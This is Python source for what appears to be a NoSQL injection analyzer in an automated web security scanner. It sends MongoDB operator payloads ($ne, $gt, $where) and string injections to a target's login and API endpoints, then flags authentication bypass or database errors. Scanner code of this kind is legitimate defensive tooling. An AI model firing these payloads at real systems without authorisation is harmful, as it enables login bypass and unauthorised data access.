"""NoSQL Injection Analyzer — tests for MongoDB/NoSQL injection via JSON operators."""

import json
from agents.analyzers.base_analyzer import BaseAnalyzer


class NoSQLInjectionAnalyzer(BaseAnalyzer):
    name = "NoSQL Injection"
    category = "NoSQL Injection"

    async def analyze(self, attack_surface, state, scan_id, target_url, email):
        client = await self.get_client()
        test_results = []

        nosql_payloads = [
            # MongoDB operator injection
            ({"$gt": ""}, "MongoDB $gt operator"),
            ({"$ne": ""}, "MongoDB $ne operator"),
            ({"$regex": ".*"}, "MongoDB $regex operator"),
            ({"$exists": True}, "MongoDB $exists operator"),
            ({"$where": "1==1"}, "MongoDB $where injection"),
        ]

        # String-based NoSQL payloads for form fields
        string_payloads = [
            ("' || '1'=='1", "NoSQL string injection"),
            ('{"$gt":""}', "NoSQL operator in string"),
            ("true, $where: '1 == 1'", "NoSQL $where string"),
            (";return true;", "NoSQL return injection"),
        ]

        nosql_error_indicators = [
            "mongoerror", "mongoclient", "mongoose", "bson",
            "mongodb", "documentnotfounderror", "castError",
            "json parse error", "unexpected token", "syntaxerror",
            "operator", "$where", "mapreduce",
        ]

        try:
            # Test auth endpoints with operator injection
            for flow in attack_surface.auth_flows:
                endpoint = flow.get("endpoint", "")
                if not endpoint:
                    continue
                full_url = self.build_url(target_url, endpoint)
                fields = flow.get("fields", [])

                # Get baseline
                baseline_data = {"email": "test@test.com", "password": "wrongpassword123"}
                baseline_resp = await self.safe_post(client, full_url, json=baseline_data)
                baseline_status = baseline_resp.status_code if baseline_resp else 0
                baseline_body = baseline_resp.text if baseline_resp else ""

                for payload_obj, desc in nosql_payloads:
                    # Inject operator into each field
                    for field_name in ["email", "username", "password", "user"]:
                        inject_data = {field_name: payload_obj}
                        if field_name != "password":
                            inject_data["password"] = payload_obj

                        await self.emit_attempt(scan_id, endpoint, "POST", "NoSQL Injection",
                            json.dumps(inject_data, default=str))

                        resp = await self.safe_post(client, full_url, json=inject_data)
                        if not resp:
                            continue

                        body = resp.text.lower()
                        test_results.append({
                            "endpoint": endpoint, "method": "POST",
                            "payload": json.dumps(inject_data, default=str),
                            "status": resp.status_code,
                            "body_snippet": body[:500],
                            "baseline_status": baseline_status,
                            "description": desc,
                        })

                        # Check for auth bypass
                        if resp.status_code == 200 and baseline_status != 200:
                            try:
                                resp_data = resp.json()
                                if any(resp_data.get(k) for k in
                                       ["token", "access_token", "jwt", "session", "user"]):
                                    await self.add_finding(state,
                                        "NoSQL Injection (Auth Bypass)", "critical",
                                        endpoint, "POST", json.dumps(inject_data, default=str),
                                        f"Authentication bypassed using {desc} — got auth token (HTTP 200 vs baseline {baseline_status})",
                                        "CWE-943", email)
                                    break
                            except Exception:
                                pass

                        # Check for error messages revealing NoSQL
                        if any(ind in body for ind in nosql_error_indicators):
                            await self.add_finding(state,
                                "NoSQL Injection (Error-based)", "high",
                                endpoint, "POST", json.dumps(inject_data, default=str),
                                f"NoSQL error indicator in response: {desc} (HTTP {resp.status_code})",
                                "CWE-943", email)
                            break

            # Test API routes
            for route in attack_surface.api_routes[:15]:
                path = route.get("path", "")
                method = route.get("method", "GET").upper()
                if not path:
                    continue
                full_url = self.build_url(target_url, path)

                if method in ("POST", "PUT", "PATCH"):
                    for payload_obj, desc in nosql_payloads[:3]:
                        inject_data = {"filter": payload_obj, "query": payload_obj, "id": payload_obj}
                        await self.emit_attempt(scan_id, path, method, "NoSQL Injection", desc)

                        resp = await self.safe_post(client, full_url, json=inject_data)
                        if not resp:
                            continue

                        body = resp.text.lower()
                        test_results.append({
                            "endpoint": path, "method": method,
                            "payload": json.dumps(inject_data, default=str),
                            "status": resp.status_code,
                            "body_snippet": body[:500],
                        })

                        if any(ind in body for ind in nosql_error_indicators):
                            await self.add_finding(state,
                                "NoSQL Injection", "high",
                                path, method, json.dumps(inject_data, default=str),
                                f"NoSQL error indicator: {desc}",
                                "CWE-943", email)
                            break

                # GET with string payloads
                for payload, desc in string_payloads:
                    await self.emit_attempt(scan_id, path, "GET", "NoSQL Injection", payload)
                    resp = await self.safe_get(client, full_url,
                        params={"id": payload, "q": payload, "filter": payload})
                    if not resp:
                        continue

                    body = resp.text.lower()
                    test_results.append({
                        "endpoint": path, "method": "GET",
                        "payload": payload, "status": resp.status_code,
                        "body_snippet": body[:500],
                    })

                    if any(ind in body for ind in nosql_error_indicators):
                        await self.add_finding(state,
                            "NoSQL Injection", "high",
                            path, "GET", payload,
                            f"NoSQL error indicator in GET response: {desc}",
                            "CWE-943", email)
                        break

            await self.claude_analyze(scan_id, test_results, state, email)
        finally:
            await self.close_client()
